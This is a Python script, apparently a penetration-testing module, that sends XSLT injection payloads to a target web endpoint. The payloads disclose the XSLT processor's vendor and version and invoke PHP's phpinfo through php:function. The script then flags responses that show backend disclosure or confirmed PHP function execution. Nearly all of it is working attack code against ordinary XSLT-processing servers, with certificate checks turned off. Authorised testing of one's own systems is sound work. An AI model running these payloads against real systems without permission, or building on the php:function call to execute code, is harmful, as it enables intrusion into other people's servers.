#!/usr/bin/env python3
"""
xslt_injection_test.py

XSLT Injection Testing Module
Tests XSLT processing vulnerabilities

Includes:
- Backend information disclosure
- PHP function injection
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin
from datetime import datetime

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# XSLT injection payloads
XSLT_PAYLOADS = {
    'backend_info': '''<?xml version="1.0" encoding="UTF-8"?>
<html xsl:version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:php="http://php.net/xsl">
	<body>
		<xsl:text>xsl:vendor = </xsl:text><xsl:value-of select="system-property('xsl:vendor')"/><br/>
		<xsl:text>xsl:version = </xsl:text><xsl:value-of select="system-property('xsl:version')"/><br/>
	</body>
</html>''',
    
    'php_injection': '''<?xml version="1.0" encoding="UTF-8"?>
<html xsl:version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:php="http://php.net/xsl">
	<body>
		<xsl:value-of name="bugbounty" select="php:function('phpinfo')"/>
	</body>
</html>''',
}

def test_xslt_injection(endpoint_url, payload_name, payload, session):
    """Test XSLT injection with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'payload_name': payload_name,
        'status_code': None,
        'xslt_processed': False,
        'backend_info_disclosed': False,
        'php_function_executed': False,
        'response_preview': None,
        'error': None
    }
    
    try:
        # Send XSLT payload
        headers = {
            'Content-Type': 'application/xml',
            'User-Agent': 'XSLTInjectionTest/1.0',
            'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
        }
        
        resp = session.post(
            endpoint_url,
            data=payload,
            headers=headers,
            timeout=15,
            verify=False
        )
        
        result['status_code'] = resp.status_code
        result['response_preview'] = resp.text[:500]
        
        # Check for XSLT processing indicators
        # 1. Backend information
        if 'xsl:vendor' in resp.text or 'xsl:version' in resp.text:
            result['xslt_processed'] = True
            result['backend_info_disclosed'] = True
        
        # 2. PHP function execution
        php_indicators = ['PHP Version', 'phpinfo', 'System', 'Build Date']
        if any(indicator in resp.text for indicator in php_indicators):
            result['xslt_processed'] = True
            result['php_function_executed'] = True
        
        # 3. XSLT error messages
        xslt_errors = ['xsl:', 'XSLT', 'transform', 'stylesheet']
        if any(error in resp.text for error in xslt_errors):
            result['xslt_processed'] = True  # XSLT processor detected
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 xslt_injection_test.py <BASE_URL> [endpoint]")
        print("Example: python3 xslt_injection_test.py http://target.com /transform")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/transform'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"xslt_injection_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("XSLT Injection Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print("")
    print("[*] ADVANCED MODULE - Testing XSLT injection")
    print("    Includes: backend info disclosure, PHP function injection")
    print("")
    
    session = requests.Session()
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each XSLT payload
    for payload_name, payload in XSLT_PAYLOADS.items():
        print(f"[*] Testing {payload_name}...")
        result = test_xslt_injection(full_endpoint, payload_name, payload, session)
        all_results.append(result)
        
        if result.get('php_function_executed'):
            print(f"  [CRITICAL] {payload_name}: PHP function execution confirmed!")
        elif result.get('backend_info_disclosed'):
            print(f"  [✓] {payload_name}: Backend information disclosed")
        elif result.get('xslt_processed'):
            print(f"  [✓] {payload_name}: XSLT processing detected")
    
    # Save results
    summary_path = os.path.join(results_dir, 'xslt_injection_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'xslt_processed': len([r for r in all_results if r.get('xslt_processed')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  XSLT processing detected: {len([r for r in all_results if r.get('xslt_processed')])}")

if __name__ == "__main__":
    main()



